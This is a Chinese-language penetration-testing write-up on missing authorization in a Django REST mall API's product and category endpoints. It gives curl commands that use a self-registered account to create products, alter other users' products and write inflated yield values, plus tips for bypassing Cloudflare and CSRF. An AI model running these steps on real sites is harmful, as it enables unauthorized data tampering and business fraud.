# DRF 商城 /api/v1/mall/products/ 与 /product-types/ —— 功能级 + 对象级授权双缺失

## 原理
`/api/v1/mall/products/`（含 `{id}/`）与 `/api/v1/mall/product-types/` 两个 ViewSet
只挂了 `IsAuthenticated` 类权限，**没有管理员角色门（功能级）也没有 owner/租户过滤（对象级）**：

- POST/PUT/PATCH/DELETE 对所有登录用户开放；
- `get_queryset()` 直接 `Product.objects.all()`，PATCH/DELETE 按 PK 直取，无归属校验；
- 字段级也没有范围校验：`income_amount` / `daily_yield_percentage` / `is_prize` 任意写入。

结果是「自注册一个最低权账号 → 增删改全站商品与商品分类 → 改他人商品收益率」。
阴性对照很关键：**同一命名空间的匿名请求是 401**，所以这**不是**免认证，而是认证后的零授权
（`roles=[]` 的普通用户）。这类「只挂 IsAuthenticated」的 DRF 商品/配置域在国内 SaaS 与自营商城上极其常见。

## 前置条件
- 目标为 DRF 或同结构的 REST 商城（`/api/v1/...` 前缀 + 末尾斜杠 + `{"code":0,"msg":"成功","data":...}` 信封）。
- 一个自注册账号即可（注册若无验证码/短信校验则零成本）。
- curl 一律 `--noproxy '*'` 直连；Cloudflare 前置时优先直连源站 `--resolve`/`-H 'Host:'` 更稳。

## 复现（五步，含阴性对照与回滚）
```bash
U='<手机号>'; P='<口令>'; T='https://<target>'; J='Content-Type: application/json'

# 0) 取 token 并自证最低权限（关键：roles=[]）
TOK=$(curl -sk --noproxy '*' -X POST -H "$J" \
  -d "{\"phone_number\":\"$U\",\"password\":\"$P\"}" "$T/api/v1/user/login/" \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["access"])')
curl -sk --noproxy '*' -H "Authorization: Bearer $TOK" "$T/api/v1/user/usersProfile/"
#   期望 200 → {"id":...,"roles":[],"balance":"0.000",...}

# 1) 阴性对照：无凭据必须 401（证明不是免认证）
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' -X POST -H "$J" \
  -d '{"name":"noauth-probe","price":"0.01"}' "$T/api/v1/mall/products/"
#   期望 401 {"code":-1,"msg":"Authentication credentials were not provided."}

# 2) 功能级缺失：低权用户创建全站可见商品
curl -sk --noproxy '*' -X POST -H "Authorization: Bearer $TOK" -H "$J" \
  -d '{"name":"probe-<rand>","price":"0.01","stock":1,"status":1,
       "daily_yield_percentage":"0.00","income_amount":"0.00","product_type":1}' \
  "$T/api/v1/mall/products/"
#   期望 200 {"code":0,"msg":"成功","data":{"id":<new>,...}}
#   回读 GET /api/v1/mall/products/ 出现该 id（列表条数 +1）

# 3) 对象级缺失：改他人商品（挑一个低价值自有测试位，或立刻回滚）
curl -sk --noproxy '*' -X PATCH -H "Authorization: Bearer $TOK" -H "$J" \
  -d '{"name":"probe-renamed-<rand>"}' "$T/api/v1/mall/products/<他人id>/"
#   期望 200 且 GET 回读新名
curl -sk --noproxy '*' -X OPTIONS -H "Authorization: Bearer $TOK" \
  -D- -o /dev/null "$T/api/v1/mall/products/<他人id>/"
#   期望响应头 allow: GET,PUT,PATCH,DELETE,HEAD,OPTIONS（对任意 id 全方法开放）

# 4) 业务字段无范围校验：写收益参数
curl -sk --noproxy '*' -X PATCH -H "Authorization: Bearer $TOK" -H "$J" \
  -d '{"income_amount":"999999.00","daily_yield_percentage":"999.00","is_prize":true}' \
  "$T/api/v1/mall/products/<new>/"
#   期望 200 并原样回显这些值

# 5) 分类接口同样开放 + 全量回滚
curl -sk --noproxy '*' -X POST -H "Authorization: Bearer $TOK" -H "$J" \
  -d '{"name":"type-<rand>","description":"authz probe"}' "$T/api/v1/mall/product-types/"
#   期望 200 data.id=<new type>
curl -sk --noproxy '*' -X PATCH -H "Authorization: Bearer $TOK" -H "$J" -d '{"name":"<原名>"}' "$T/api/v1/mall/products/<他人id>/"
curl -sk --noproxy '*' -X DELETE -H "Authorization: Bearer $TOK" "$T/api/v1/mall/products/<new>/"       # 期望 204，回读 404（软删）
curl -sk --noproxy '*' -X DELETE -H "Authorization: Bearer $TOK" "$T/api/v1/mall/product-types/<new>/"  # 期望 204
```

## 判据表
| 现象 | 结论 |
|---|---|
| 无凭据写 → 401 | 认证门存在（阴性对照成立，排除「免认证」误判） |
| roles=[] 用户 POST 成功并回读入库 | 功能级授权缺失成立 |
| PATCH 他人 id 200 且回读生效 / OPTIONS 全方法 | 对象级授权缺失成立 |
| `income_amount` / `daily_yield_percentage` / `is_prize` 原样回显 | 字段级无范围校验，影响全站收益计算 |
| 401 出现在所有写方法上 | 该实例已加固，本条不成立 |

## 失败常见原因
1. 用管理员账号测 → 全部 200 属正常语义，必须用**自注册最低权**账号（先看 `roles`）。
2. 只测 GET 不测写 → 读面常有意公开，写面才是缺陷点。
3. 忘记 `/` 结尾 → DRF 常 301 或 404，误判「接口不存在」。
4. 走 mitm 代理 → 响应被改写/不录制，判据失真；`--noproxy '*'` 直连。
5. CSRF：若目标同时挂 SessionAuthentication，用 **Bearer JWT** 走 TokenAuthentication 可绕开 CSRF。

## 影响与边界（诚实）
- 可增删改**全站商品与分类**，并可写入异常收益参数（`daily_yield_percentage=999`、`income_amount=999999`）
  → 直接影响前台展示、收益计算与「中奖」标记（`is_prize`），是业务完整性破坏而非单纯信息泄露。
- 定 high 而非 critical：**未打通下单/支付/资金下发**；未取得管理员身份。
- 必须回滚：改他人数据前先记录原值，测后恢复；自建对象全部 DELETE。